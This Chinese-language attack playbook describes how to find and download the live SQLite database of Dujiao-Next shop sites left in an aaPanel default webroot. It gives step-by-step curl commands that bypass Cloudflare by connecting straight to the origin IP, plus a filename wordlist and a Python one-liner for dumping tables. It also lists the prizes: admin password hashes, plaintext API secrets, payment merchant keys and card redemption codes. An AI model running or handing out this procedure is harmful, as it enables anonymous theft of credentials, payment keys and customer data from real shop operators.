# 背景
aaPanel/aapanel 新建站点的默认 webroot（index.html「Site is created successfully!」）常被运维当作临时目录，Dujiao-Next（Go+GORM，SQLite 存储）的 dujiao.db 可能被 cp/备份/软链到该 webroot。一旦命中即整库下载：admins bcrypt 哈希、users、orders、payments、card_secrets（兑换凭证）、product_skus、api_credentials（明文 api_key/api_secret 256hex）、payment_channels（config_json 明文含 epay/epusdt/bepusdt 商户密钥与网关地址）、site_connections、admin_login_logs、casbin_rule、settings 全部到手。

# 前置条件
- 目标为 Dujiao-Next 系站点（或同运营者其他子域/源站 IP 上跑过 Dujiao-Next）。
- 主域常被 Cloudflare 前置：需 --resolve 直连源站 IP。
- 执行机挂系统代理时必须 --noproxy '*'，否则拿到代理/CDN 假响应。
- 全程匿名只读 GET，无需 Cookie/Token。

# 复现步骤
## 1) 阴性基线：随机路径
curl --noproxy '*' -sk --http1.1 -m 10 --resolve api.<domain>:443:<源站IP> https://api.<domain>/<REDACTED>_<ts>
期望：404 / ~58296B 默认 404 页。后续候选必须与该基线有显著体积/类型差异才算命中。

## 2) vhost 可达性
curl ... https://api.<domain>/
期望：200 / ~1366B / title「Site is created successfully!」→ aaPanel 默认站，典型 webroot 候选。

## 3) 整库下载（核心）
curl --noproxy '*' -sk --http1.1 -m 60 --resolve api.<domain>:443:<源站IP> -o dujiao.db https://api.<domain>/dujiao.db
判据：200 + application/octet-stream + file 命令显示「SQLite 3.x database, writer 3.x」。
两次下载字节数增长 → live 库（正在被业务写入），非陈旧备份。

## 4) 解析库
python3 -c "import sqlite3; c=sqlite3.connect('dujiao.db'); [print(r) for r in c.execute('select name from sqlite_master where type=\"table\"')]"
逐表 count(*)。关键表：admins/users/orders/payments/card_secrets/product_skus/api_credentials/payment_channels/site_connections/admin_login_logs/casbin_rule/settings。

# 词表（对该类 vhost 逐条试，配合步骤1基线）
dujiao.db / dujiaoka.db / data.db / app.db / main.db / database.db / db.sqlite3 / dujiao.db.bak / dujiao-backup.db 等；同一操作也适用于 .sql / .zip / .tar.gz 备份名。

# 失败常见原因
- 走了 Cloudflare 而没 --resolve 直连源站：CF 返回 403/404 干扰判据。
- 系统代理未加 --noproxy '*'：拿到代理缓存/假 200。
- 只试主域不试子域：库常在 api./admin./static. 等 vhost 的独立 webroot。
- 大文件下载超时：-m 放到 60s+，或分块 -r 断点续传。
- 下载成功但 file 显示 HTML：其实是默认 404 页/跳转页，回体积基线比对。